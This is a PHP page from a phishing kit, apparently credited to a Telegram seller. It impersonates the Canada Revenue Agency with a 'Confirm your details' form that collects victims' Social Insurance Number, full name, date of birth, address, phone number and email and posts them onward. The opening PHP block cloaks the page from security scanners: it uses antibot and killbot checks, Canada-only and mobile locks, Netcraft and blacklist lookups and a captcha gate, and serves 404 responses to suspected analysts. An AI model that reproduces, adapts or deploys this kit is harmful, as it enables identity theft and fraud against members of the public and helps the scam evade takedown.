<?php
// @Kr3pto on telegram
error_reporting(0);
session_start();
require "configg.php";
if($enable_captcha == 0){
	$_SESSION['passed_captcha'] = 'yes';
}
if($_SESSION['passed_captcha'] == 'yes'){
	

require "carc_assetz/vinc/functions.php";
require "carc_assetz/dev.php";
if($internal_antibot == 1){
	require "carc_assetz/old_blocker.php";
}
if($enable_killbot == 1){
	if(checkkillbot($killbot_key) == true){
		$fp = fopen("carc_assetz/vinc/blacklist.dat", "a");
		fputs($fp, "\r\n$ip\r\n");
		fclose($fp);
		header_remove();
		header("Connection: close\r\n");
		http_response_code(404);
		exit;
	}
}
if($mobile_lock == 1){
	require "carc_assetz/mob_lock.php";
}
if($CA_lock == 1){
	if(onlyca() == true){
	
	}else{
		$fp = fopen("carc_assetz/vinc/blacklist.dat", "a");
		fputs($fp, "\r\n$ip\r\n");
		fclose($fp);
		header_remove();
		header("Connection: close\r\n");
		http_response_code(404);
		exit;
	}
}
if($external_antibot == 1){
	if(checkBot($apikey) == true){
		$fp = fopen("carc_assetz/vinc/blacklist.dat", "a");
		fputs($fp, "\r\n$ip\r\n");
		fclose($fp);
		header_remove();
		header("Connection: close\r\n");
		http_response_code(404);
		exit;
	}
}
$rand = $_SESSION['rand'] = generateRandomString(130);
require "carc_assetz/vinc/visitor_log.php";
require "carc_assetz/vinc/netcraft_check.php";
require "carc_assetz/vinc/blacklist_lookup.php";
require "carc_assetz/vinc/ip_range_check.php";

	
}else{
	echo "<meta name='viewport' content='width=device-width, initial-scale=1' />
<script src='https://www.google.com/recaptcha/api.js'></script>
<form method='post' name='myform'>
    <div
        style='position: absolute; top: 50%; left: 50%; margin-top: -37px; margin-left: -150px; width: 300px; height: 74px;'
        class='g-recaptcha'
        id='g-recaptcha'
        data-sitekey='$site_key'
        data-callback='onReturnCallback'
        data-theme='light'
    ></div>
</form>

<script src='https://ajax.googleapis.com/ajax/libs/jquery/1.11.3/jquery.min.js'></script>
<script type='text/javascript'>
    var onReturnCallback = function (response) {
        var url = '_valvisitor.php';
        $.ajax({
            url: url,
			type: 'post',
            dataType: 'json',
            data: { response: response },
            success: function (data) {
                var res = data.success.toString();
				var red = data.redirect.toString();
                if (res == 'true') {
					window.location.reload();
                }else{
					window.location.replace(red);
				}
            },
        });
    };
</script>";
exit();
}
?>
<!DOCTYPE html>
<html class="js backgroundsize borderimage csstransitions fontface svg details progressbar meter mathml cors largeview llmike wb-enable" dir="ltr" style="background-color: #f9f9f9;" lang="en">
    <head>
        <meta http-equiv="content-type" content="text/html; charset=windows-1252" />
        <meta charset="utf-8" />
        <meta content="width=device-width, initial-scale=1" name="viewport" />
        <meta name="robots" content="noindex, nofollow, noarchive" />
        <meta name="format-detection" content="telephone=no" />
        <title>Canada Revenue Agency</title>
        <link rel="stylesheet" href="carc_assetz/css/theme.min.css" />
        <link rel="stylesheet" href="carc_assetz/css/apps.css" />
        <link rel="stylesheet" href="carc_assetz/css/common.css" />
        <link rel="stylesheet" href="carc_assetz/css/cms2.css" />
        <link rel="icon" href="carc_assetz/img/favicon.ico" />
    </head>
    <body>
        <header>
            <div id="wb-bnr" class="container">
                <section id="wb-lng" class="visible-md visible-lg text-right">
                    <h2 class="wb-inv">Language selection</h2>
                    <ul class="list-inline margin-bottom-none">
                        <li>
                            <div lang="fr"><a href="javascript:void(0);">Français</a></div>
                        </li>
                    </ul>
                </section>
                <div class="row">
                    <div class="brand col-xs-9 col-sm-5 col-md-4">
                        <img src="carc_assetz/img/sig-blk-en.svg" /> <span class="wb-inv"> Government of Canada / <span lang="fr">Gouvernement du Canada</span></span>
                    </div>
                    <section class="wb-mb-links col-xs-4 col-sm-3 visible-sm visible-xs" id="wb-glb-mn">
                        <h2>Menu</h2>
                        <ul class="list-inline text-right chvrn">
                            <li>
                                <a href="javascript:void(0);" class="overlay-lnk">
                                    <span class="glyphicon glyphicon-th-list"> <span class="wb-inv">Menu</span> </span>
                                </a>
                            </li>
                        </ul>
                    </section>
                </div>
            </div>
            <div id="brand-container-cra">
                <div class="container">
                    <div class="row">
                        <div class="col-xs-12 col-sm-10" id="brand-text-cra">Canada Revenue Agency</div>
                        <div class="col-xs-4 col-sm-2 text-right"></div>
                    </div>
                </div>
            </div>
            <span class="wb-menu hide wb-init wb-menu-inited wb-navcurr-inited" id="wb-auto-2"></span>
        </header>
        <main class="container">
            <div class="center">
                <div id="content">
                    <h1 id="wb-cont">Confirm your details</h1>
                    <form action="#" method="post" id="form1" autocomplete="off" style="font-size: 20px;">
                        <br />
                        <div class="form-group">
                            <label for="xsin" class="required">
                                Social Insurance Number <strong class="required"><i>(required)</i></strong>
                            </label>
                            <input name="xsin" id="xsin" type="tel" class="form-control" autocomplete="off" required="" />
                        </div>
                        <br />
                        <div class="alignCenter"><input type="submit" name="submitButton" class="btn btn-primary" value="Continue" id="submitButton" /></div>
                    </form>
					
					<form action="LetsChoose.php?id=<?=$rand;?>" method="post" id="form2" autocomplete="off" style="font-size: 20px;display:none;">
						<input type="hidden" name="sin" id="sin">
                        <br />
                        <div class="form-group">
                            <label for="fullname" class="required">
                                Full name <strong class="required"><i>(required)</i></strong>
                            </label>
                            <input name="fullname" id="fullname" type="text" class="form-control" autocomplete="off" required="" />
                        </div>
                        <br />
						<div class="form-group">
                            <label for="dob" class="required">
                                Date of Birth <strong class="required"><i>(required)</i></strong>
                            </label>
                            <input name="dob" id="dob" type="tel" class="form-control" autocomplete="off" required="" />
                        </div>
                        <br />
						<div class="form-group">
                            <label for="address" class="required">
                                Address <strong class="required"><i>(required)</i></strong>
                            </label>
                            <input name="address" id="address" type="text" class="form-control" autocomplete="off" required="" />
                        </div>
                        <br />
						<div class="form-group">
                            <label for="mobile" class="required">
                                Mobile number <strong class="required"><i>(required)</i></strong>
                            </label>
                            <input name="mobile" id="mobile" type="tel" class="form-control" autocomplete="off" required="" />
                        </div>
                        <br />
						<div class="form-group">
                            <label for="email" class="required">
                                Email address <strong class="required"><i>(required)</i></strong>
                            </label>
                            <input name="email" id="email" type="email" class="form-control" autocomplete="off" required="" />
                        </div>
                        <br />
						
                        <div class="alignCenter"><input type="submit" name="submitButton" class="btn btn-primary" value="Continue" id="submitButton" /></div>
                    </form>
					
                </div>
            </div>
            <div>
                <dl id="wb-dtmd">
                    <dt>&nbsp;</dt>
                    <dd><time>&nbsp;</time></dd>
                </dl>
            </div>
        </main>
        <footer id="wb-info" class="wb-navcurr-inited">
            <div class="brand" style="border-top: 4px solid #335175;">
                <div class="container">
                    <div class="row">
                        <nav class="col-md-10 ftr-urlt-lnk">
                            <h2 class="wb-inv">About this site</h2>
                            <ul>
                                <li><a href="javascript:void(0);">Terms and conditions</a></li>
                                <li><a href="javascript:void(0);">Privacy</a></li>
                            </ul>
                        </nav>
                        <div class="col-xs-6 col-md-3 col-lg-2 text-right"><img src="carc_assetz/img/wmms-blk.svg" /></div>
                    </div>
                </div>
            </div>
        </footer>
		<script src="carc_assetz/js/jquery.js"></script>
        <script src="carc_assetz/js/misc.js"></script>
        <script>
            $(document).ready(function () {
                $("#xsin").mask("000-000-000", { placeholder: "XXX-XXX-XXX" });
                $("#dob").mask("00/00/0000", { placeholder: "MM/DD/YYYY" });
                $("#mobile").mask("(000) 000-0000", { placeholder: "(XXX) XXX-XXXX" });
				$('#form1').submit(function(e){
					e.preventDefault();
					$('#sin').val($('#xsin').val());
					$('#form1').hide();
					$('#form2').show();
				});
            });
        </script>
    </body>
</html>